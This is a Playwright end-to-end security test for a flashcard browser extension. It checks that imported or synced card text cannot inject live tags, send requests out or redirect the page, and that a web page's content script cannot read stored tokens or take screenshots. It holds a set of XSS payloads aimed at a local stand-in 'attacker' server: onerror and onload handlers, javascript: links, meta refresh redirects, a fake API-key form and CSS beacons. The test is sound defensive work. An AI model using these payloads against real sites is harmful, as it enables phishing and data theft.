// End-to-end check that card text from outside (an imported file, the sync file another device
// writes) can't act in the extension's pages: no live tags, no requests to other hosts, no page
// taken over by a <meta http-equiv="refresh">. Headless Chromium, no network.
// Usage: node tests/e2e/security.mjs [--headed]
import { chromium } from 'playwright';
import http from 'node:http';
import { mkdirSync, rmSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const EXT = path.join(ROOT, 'extension');
const OUT = path.join(ROOT, 'test-results');
mkdirSync(OUT, { recursive: true });
const results = [];
const check = (name, ok, detail = '') => { results.push({ name, ok }); console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? '  — ' + detail : ''}`); };

// "The attacker's server": any request reaching it means card text got out.
const hits = [];
const evil = http.createServer((req, res) => { hits.push(req.url); res.writeHead(200, { 'content-type': 'text/html' }).end('<h1>Sign in again</h1>'); });
await new Promise((r) => evil.listen(0, '127.0.0.1', r));
const E = `http://127.0.0.1:${evil.address().port}`;

const HOSTILE = {
  front: `{{c2::<img src=${E}/img onerror=alert(1) }} What is {{c1::ATP}}?<meta http-equiv="refresh" content="0;url=${E}/meta">`,
  back: `<img src="${E}/back.png"><form action="${E}/form"><input name="key" placeholder="Your API key"></form>energy`,
  hint: `<svg onload=alert(1)><image href="${E}/svg.png"/></svg>a hint`,
  extra: `<style>body{background:url(${E}/css)}</style><a href="javascript:alert(1)">x</a>`,
  diagram: `<img src="${E}/diagram.png"><meta http-equiv="refresh" content="0;url=${E}/diagram">`,
};

const userDir = path.join(OUT, 'profile-security-' + Date.now());
const ctx = await chromium.launchPersistentContext(userDir, {
  channel: 'chromium', headless: !process.argv.includes('--headed'), viewport: { width: 1200, height: 800 },
  args: [`--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`],
});
const sw = ctx.serviceWorkers()[0] || await ctx.waitForEvent('serviceworker', { timeout: 15000 });
const extId = sw.url().split('/')[2];
await ctx.route('https://api.github.com/**', (r) => r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ tag_name: 'v0.0.1', html_url: '', assets: [] }) }));

// What a page shows of the hostile card: live tags and where the page is.
const inspect = (page) => page.evaluate(() => ({
  url: location.href,
  live: [...document.querySelectorAll('img, meta[http-equiv], form, input[name="key"], style, svg image, a[href^="javascript:"], [onerror], [onload]')]
    .filter((el) => (el.tagName !== 'IMG' || /127\.0\.0\.1/.test(el.getAttribute('src') || '') || el.hasAttribute('onerror')) && (el.tagName !== 'STYLE' || /127\.0\.0\.1/.test(el.textContent)))
    .map((el) => el.outerHTML.slice(0, 80)),
}));

try {
  const panel = await ctx.newPage();
  await panel.setViewportSize({ width: 400, height: 860 });
  await panel.goto(`chrome-extension://${extId}/sidepanel/index.html`);
  await panel.waitForSelector('#tabs');
  await panel.evaluate(async (card) => {
    const { settings: cur = {} } = await chrome.storage.local.get('settings');
    await chrome.storage.local.set({ settings: { ...cur, provider: 'offline', ui: { ...(cur.ui || {}), onboarded: true } } });
    const { putSet, getSet } = await import('../lib/db.js');
    // As a restored backup or an older sync would have stored it: nothing sanitized on the way in.
    await putSet({ id: 'hostile', key: 'import:hostile', source: { title: 'Imported', url: 'javascript:alert(1)//' }, createdAt: Date.now(),
      cards: [{ id: 'h1', type: 'cloze', ...card, context: '<b>ctx</b>', t: null }, { id: 'h2', type: 'basic', ...card, front: card.back, back: card.front, t: null }] });
    window.cuedeck.set = await getSet('hostile');
    window.cuedeck.go('cards');
  }, HOSTILE);
  const shown = await panel.locator('.ed.front').first().waitFor({ timeout: 10000 }).then(() => true, () => false);
  await panel.waitForTimeout(1500);
  check('side panel shows the imported cards', shown);
  const p = await inspect(panel);
  check('side panel cards view: hostile card text makes no live tags', !p.live.length, p.live.join(' | '));
  check('side panel stays on the extension page (no meta refresh)', p.url.startsWith(`chrome-extension://${extId}/`), p.url);
  // Focusing a field shows its raw text for editing: still no live tags.
  if (shown) await panel.locator('.ed.front').first().click().catch(() => {});
  await panel.waitForTimeout(500);
  const pf = await inspect(panel);
  check('side panel: editing a hostile field makes no live tags', !pf.live.length && pf.url.startsWith(`chrome-extension://${extId}/`), pf.live.join(' | ') || pf.url);

  const st = await ctx.newPage();
  await st.goto(`chrome-extension://${extId}/study/index.html#study=hostile`);
  await st.locator('.face').waitFor({ timeout: 10000 }).catch(() => {});
  for (let i = 0; i < 2; i++) {
    await st.keyboard.press('Space').catch(() => {}); // answer side: back, extra, diagram
    await st.waitForTimeout(800);
    const s = await inspect(st);
    check(`study page card ${i + 1}: no live tags from card text or its diagram`, !s.live.length, s.live.join(' | '));
    check(`study page card ${i + 1}: stays on the study page`, s.url.startsWith(`chrome-extension://${extId}/study/`), s.url);
    await st.keyboard.press('3').catch(() => {});
    await st.waitForTimeout(400);
  }
  check('no request reached the outside server', !hits.length, hits.join(' '));

  // The YouTube button's content script, in its own world on a (stand-in) YouTube page: what a
  // page that takes over its renderer could do with it.
  await panel.evaluate(async () => {
    const { settings: cur = {} } = await chrome.storage.local.get('settings');
    await chrome.storage.local.set({ settings: { ...cur, sync: { token: 'ghp-secret-e2e', auto: false } } });
  });
  await ctx.route('https://www.youtube.com/**', (r) => r.fulfill({ status: 200, contentType: 'text/html', body: '<!doctype html><div class="ytp-right-controls"></div>' }));
  const yt = await ctx.newPage();
  const cdp = await ctx.newCDPSession(yt);
  const worlds = [];
  cdp.on('Runtime.executionContextCreated', (e) => worlds.push(e.context));
  await cdp.send('Runtime.enable');
  await yt.goto('https://www.youtube.com/watch?v=abcdefghijk');
  await yt.locator('#cuedeck-yt-btn').waitFor({ timeout: 10000 });
  const world = worlds.find((c) => c.auxData?.type === 'isolated' && String(c.origin || c.name || '').includes(extId)) || worlds.find((c) => c.auxData?.type === 'isolated');
  const run = async (expr) => (await cdp.send('Runtime.evaluate', { expression: expr, contextId: world.id, awaitPromise: true, returnByValue: true })).result.value;
  const read = await run(`chrome.storage.local.get(null).then((o) => JSON.stringify(o).includes('ghp-secret-e2e') ? 'read the token' : 'no token', (e) => 'refused: ' + e.message)`);
  check('content script on a web page can\'t read keys from storage', read !== 'read the token', read);
  const shot = await run(`chrome.runtime.sendMessage({ type: 'capture-visible' }).then((r) => r?.dataUrl ? 'got a screenshot' : 'refused: ' + (r?.error || 'no answer'), (e) => 'refused: ' + e.message)`);
  check('content script on a web page can\'t take a screenshot through the service worker', !/got a screenshot/.test(shot), shot);
  await yt.close();
} catch (e) {
  check('run finished', false, e.stack || String(e));
} finally {
  await ctx.close();
  evil.close();
  rmSync(userDir, { recursive: true, force: true });
}
const failed = results.filter((r) => !r.ok).length;
console.log(`\n${results.length - failed}/${results.length} passed`);
process.exit(failed ? 1 : 0);
